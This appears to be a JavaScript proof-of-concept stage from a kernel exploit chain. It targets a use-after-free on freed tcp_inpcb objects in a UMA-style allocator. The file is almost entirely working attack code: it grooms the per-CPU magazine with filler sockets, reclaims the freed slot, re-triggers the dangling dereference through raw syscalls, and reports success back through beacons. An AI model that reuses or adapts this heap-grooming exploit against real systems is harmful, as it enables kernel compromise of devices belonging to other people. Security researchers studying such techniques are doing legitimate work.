// S1 UAF — magazine-aware reclaim (SURVIVABLE oracle, no reboot). Prior silence explained: the 0x1d8
// tcp_inpcb zone has per-CPU magazine cap 8 / watermark 6 (table 0x81d01f50). uma_zalloc only SERVES the
// magazine when its count >= watermark(6); below that it imports a fresh depot bucket. Freeing only L1
// (count 1) means the magazine is never served -> L1 never handed back, regardless of spray volume.
// Fix: drain the allocbucket, then free L1 PLUS ~6 filler pcbs together so the magazine reaches watermark,
// then alloc -> the magazine is swapped to the allocbucket and popped LIFO, returning L1's slot.
//   recv2>0 => the reused slot is live (inp_socket set) -> UAF deref reached a live pcb == S1 confirmed.
// Beacons: S1M.

const P = 0x5000, S = 0x1234, Q = 0x6001, P2PUDP = 3658;
const NF = 7;    // fillers freed WITH L1 to push magazine >= watermark(6)
const ND = 14;   // allocbucket drain (kept open) so reclaim allocs target the magazine
const NR = 20;   // reclaim allocs after the frees (serve the magazine, pop L1)
const SYS_SOCKET = 0x61, SYS_BIND = 0x68, SYS_LISTEN = 0x6a, SYS_CLOSE = 0x6;
const SYS_SENDTO = 0x85, SYS_RECVFROM = 0x1d, SYS_NANOSLEEP = 0xf0, SYS_GETPID = 0x14;
const DGRAM = 2, MSG_DONTWAIT = 0x80, P2P = 10;

function sc(id, a = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: a }; }
function sin(port) {
  const s = malloc(16);
  write8(s, 16); write8(s + 1, AF_INET); write8(s + 2, (port >> 8) & 0xff); write8(s + 3, port & 0xff);
  write8(s + 4, 0x7f); write8(s + 7, 1); return s;
}
function injbuf() {
  const b = [0xff, 0x87, (S >> 8) & 0xff, S & 0xff, (P >> 8) & 0xff, P & 0xff,
    0x11, 0x11, 0x11, 0x11, 0, 0, 0, 0, 0x50, 0x02, 0xff, 0xff, 0, 0, 0, 0];
  const p = malloc(b.length); for (let i = 0; i < b.length; i++) write8(p + i, b[i]); return { p, len: b.length };
}

let st = null;

function poc_run() {
  const bk = native_context.stage.backing;
  const sinP = sin(P), sinQ = sin(Q), sinU = sin(P2PUDP), inj = injbuf();
  const calls = []; let slot = 1; const push = (c) => { calls.push(c); return slot++; };

  // U beacon socket
  const u = sc(SYS_SOCKET, [AF_INET, DGRAM, 0]); u.socket = true; push(u);
  const ubind = sc(SYS_BIND, [0, sinQ, 16]);
  // L1 P2P listener
  const l1 = sc(SYS_SOCKET, [AF_INET, P2P, 0]); push(l1);
  const l1bind = sc(SYS_BIND, [0, sinP, 16]); const l1lis = sc(SYS_LISTEN, [0, 1]);
  const l1close = sc(SYS_CLOSE, [0]);
  l1.forward = [{ to: l1bind, arg: 0 }, { to: l1lis, arg: 0 }, { to: l1close, arg: 0 }];
  const rb1 = malloc(64), rb2 = malloc(64);
  const inj1 = sc(SYS_SENDTO, [0, inj.p, inj.len, 0, sinU, 16]);
  const inj2 = sc(SYS_SENDTO, [0, inj.p, inj.len, 0, sinU, 16]);
  const rcv1 = sc(SYS_RECVFROM, [0, rb1, 64, MSG_DONTWAIT, 0, 0]);
  const rcv2 = sc(SYS_RECVFROM, [0, rb2, 64, MSG_DONTWAIT, 0, 0]);
  u.forward = [{ to: ubind, arg: 0 }, { to: inj1, arg: 0 }, { to: rcv1, arg: 0 }, { to: inj2, arg: 0 }, { to: rcv2, arg: 0 }];
  const ts = (ns) => { const t = malloc(16); write64(t, 0); write64(t + 8, ns); return t; };

  // bring up U + listener, baseline inject
  push(ubind); push(l1bind); push(l1lis);
  const sl_i1 = push(inj1); push(sc(SYS_NANOSLEEP, [ts(20000000), 0])); const sl_r1 = push(rcv1);

  // drain the allocbucket (kept open) so later allocs are forced to serve the magazine
  for (let i = 0; i < ND; i++) push(sc(SYS_SOCKET, [AF_INET, P2P, 0]));

  // alloc NF fillers, capture fds
  const fillers = [];
  for (let i = 0; i < NF; i++) { const f = sc(SYS_SOCKET, [AF_INET, P2P, 0]); push(f); fillers.push(f); }

  // free L1 + all fillers together -> magazine count = NF+1 (>= watermark 6) -> magazine becomes servable
  const sl_cl = push(l1close);
  for (const f of fillers) { const c = sc(SYS_CLOSE, [0]); f.forward = [{ to: c, arg: 0 }]; push(c); }

  // reclaim: alloc NR -> magazine >= wm => swap to allocbucket => pop LIFO => L1 slot handed back
  for (let i = 0; i < NR; i++) push(sc(SYS_SOCKET, [AF_INET, P2P, 0]));

  // relisten L2 + re-trigger the UAF deref
  const l2 = sc(SYS_SOCKET, [AF_INET, P2P, 0]); push(l2);
  const l2bind = sc(SYS_BIND, [0, sinP, 16]); const l2lis = sc(SYS_LISTEN, [0, 1]);
  l2.forward = [{ to: l2bind, arg: 0 }, { to: l2lis, arg: 0 }];
  const sl_l2b = push(l2bind); push(l2lis);
  const sl_i2 = push(inj2); push(sc(SYS_NANOSLEEP, [ts(20000000), 0])); const sl_r2 = push(rcv2);
  const sl_live = push(sc(SYS_GETPID, []));

  st = { sl_i1, sl_r1, sl_cl, sl_l2b, sl_i2, sl_r2, sl_live, rb1: rb1 - bk, rb2: rb2 - bk };
  return calls;
}

function R(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }
function H(off, n) { let s = ''; for (let i = 0; i < n; i++) s += stage_view.getUint8(off + i).toString(16).padStart(2, '0'); return s; }

function poc_main() {
  if (!st) { beacon('S1M', 'state missing'); flush_beacons(); return; }
  const r1 = R(st.sl_r1), r2 = R(st.sl_r2);
  beacon('S1M', `inject1=${R(st.sl_i1)} recv1=${r1} ${r1 > 0 ? H(st.rb1, Math.min(r1, 16)) : ''} close=${R(st.sl_cl)} l2bind=${R(st.sl_l2b)}`);
  flush_beacons();
  beacon('S1M', `inject2=${R(st.sl_i2)} recv2=${r2} ${r2 > 0 ? H(st.rb2, Math.min(r2, 16)) : ''} LIVE=${R(st.sl_live)}`);
  flush_beacons();
  beacon('S1M', `VERDICT path=${r1 > 0 ? 'OK' : 'NO-BASELINE'} UAF=${r2 > 0 ? 'FIRED(reused freed inpcb after close)' : 'silent'}`);
  flush_beacons();
}
